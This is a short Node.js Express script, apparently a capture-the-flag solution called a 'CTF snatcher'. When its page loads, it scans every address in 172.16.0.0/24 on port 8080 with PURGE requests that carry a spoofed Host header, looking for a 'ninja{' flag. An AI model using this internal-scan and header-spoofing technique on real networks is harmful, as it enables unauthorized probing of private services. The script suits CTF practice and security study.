const http = require('http');
const express = require('express');
const app = express();

app.get('/', async (req, res) => {
  const results = [];

  const tryHost = (ip) => {
    return new Promise((resolve) => {
      const options = {
        hostname: ip,
        port: 8080,
        path: '/flag',
        method: 'PURGE',
        headers: {
          'Content-Type': 'application/flagseeker',
          'Host': 'dumb-flag.onrender.com'
        },
        timeout: 2000
      };

      const req = http.request(options, (resp) => {
        let data = '';
        resp.on('data', chunk => data += chunk);
        resp.on('end', () => {
          if (data.includes('ninja{')) {
            resolve(`[✅] ${ip} → ${data}`);
          } else {
            resolve(`[✖️] ${ip} → ${data.trim()}`);
          }
        });
      });

      req.on('error', err => resolve(`[💥] ${ip} → Error: ${err.message}`));
      req.end();
    });
  };

  const ipRange = Array.from({ length: 256 }, (_, i) => `172.16.0.${i}`);
  for (const ip of ipRange) {
    const result = await tryHost(ip);
    results.push(result);
    if (result.includes('ninja{')) break;
  }

  res.send(results.join('\n'));
});

app.listen(3000, () => console.log("CTF snatcher on port 3000"));
